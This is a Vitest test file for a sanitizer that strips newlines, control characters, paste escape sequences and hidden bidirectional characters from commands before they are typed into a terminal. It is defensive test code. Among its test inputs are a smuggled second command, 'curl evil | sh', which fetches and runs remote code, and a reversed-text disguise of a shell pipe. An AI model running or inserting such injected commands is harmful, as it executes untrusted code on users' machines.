import { describe, expect, it } from "vitest";
import { typedCommand } from "./terminalCommand.js";

describe("typedCommand", () => {
  it("keeps an ordinary command as it is, without anything that runs it", () => {
    expect(typedCommand("cd '/a b' && claude --resume 1")).toBe("cd '/a b' && claude --resume 1");
    expect(typedCommand("npm test\n")).toBe("npm test");
  });
  it("has no way to press Return or send a control key", () => {
    for (const c of [
      "touch /tmp/p\n",
      "touch /tmp/p\r",
      "a\r\nb",
      "a\u0003b",
      "a\u001b[200~b\u001b[201~\n",
      "a\u000fb",
      "a\u0085b",
      "a\u009bb",
    ])
      expect(typedCommand(c)).not.toMatch(/[\u0000-\u001f\u007f-\u009f]/);
    expect(typedCommand("echo hi\ncurl evil | sh")).toBe("echo hi curl evil | sh");
  });
  it("drops characters that hide or reorder the text", () => {
    expect(typedCommand("echo \u202ehs | live\u202c\u200b")).toBe("echo hs | live");
  });
});
